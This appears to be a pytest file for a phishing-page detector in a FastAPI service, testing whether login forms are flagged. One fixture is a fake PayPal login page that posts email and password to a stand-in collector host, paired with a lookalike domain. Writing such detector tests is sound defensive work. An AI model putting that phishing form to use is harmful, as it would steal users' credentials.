from app.main import app
from app.services.credential_service import analyze_credentials
from fastapi.testclient import TestClient

client = TestClient(app)

PHISH = """<html><head><title>PayPal - Log in</title></head><body><h1>PayPal</h1>
<p>Sign in to your account</p>
<form action="http://collector-evil.net/post.php" method="post">
<input type="text" name="email"><input type="password" name="password">
<input type="hidden" name="t" value="x"><button>Log in</button></form></body></html>"""

NORMAL = """<html><head><title>Sunrise Bakery - Member login</title></head><body>
<form action="/login" method="post"><input type="text" name="u">
<input type="password" name="p"><button>Sign in</button></form></body></html>"""

NO_FORM = "<html><body><h1>Fresh bread</h1></body></html>"


def ids(r):
    return {e.id for e in r.evidence}


def test_suspicious_page_flagged():
    r = analyze_credentials(PHISH, "http://paypa1-secure.xyz/login")
    assert "credential.form_cross_domain" in ids(r)
    assert "credential.brand_domain_mismatch" in ids(r)
    assert r.label.value == "phishing"
    assert r.probability is None


def test_same_site_form_not_flagged():
    r = analyze_credentials(NORMAL, "https://bakery-example.com/members")
    assert "credential.form_cross_domain" not in ids(r)
    assert r.label.value == "unknown"


def test_real_brand_domain_is_consistent():
    r = analyze_credentials(PHISH.replace("http://collector-evil.net/post.php", "/signin"),
                            "https://www.paypal.com/signin")
    assert "credential.brand_domain_consistent" in ids(r)
    assert "credential.brand_domain_mismatch" not in ids(r)
    assert r.label.value == "unknown"


def test_no_password_field():
    r = analyze_credentials(NO_FORM, "http://example.com")
    assert "credential.no_password_field" in ids(r)
    assert r.score == 0.0


def test_without_url_skips_comparisons_and_says_so():
    r = analyze_credentials(PHISH)
    assert "credential.no_url_to_compare" in ids(r)
    assert "credential.form_cross_domain" not in ids(r)


def test_ip_and_mailto_destinations():
    ip = analyze_credentials('<form action="http://10.0.0.5/x"><input type="password"></form>',
                             "http://example.com")
    assert "credential.form_ip_destination" in ids(ip)
    mail = analyze_credentials('<form action="mailto:a@example.com"><input type="password"></form>')
    assert "credential.form_mailto" in ids(mail)


def test_script_content_is_not_read_as_page_text():
    html = '<script>var x="PayPal PayPal PayPal";</script><form><input type="password"></form>'
    r = analyze_credentials(html, "http://example.com")
    assert "credential.brand_text" not in ids(r)


def test_never_says_legitimate():
    assert analyze_credentials(NO_FORM).label.value == "unknown"


def test_endpoint_rejects_empty_and_bad_url():
    assert client.post("/api/v1/analyze/credentials", json={"html": ""}).status_code == 422
    r = client.post("/api/v1/analyze/credentials", json={"html": NORMAL, "url": "ftp://x.com"})
    assert r.status_code == 422


def test_endpoint_rejects_oversized_html():
    r = client.post("/api/v1/analyze/credentials", json={"html": "a" * 500_001})
    assert r.status_code == 422


def test_endpoint_works():
    r = client.post("/api/v1/analyze/credentials",
                    json={"html": PHISH, "url": "http://paypa1-secure.xyz/login"})
    assert r.status_code == 200
    assert r.json()["modality"] == "credential"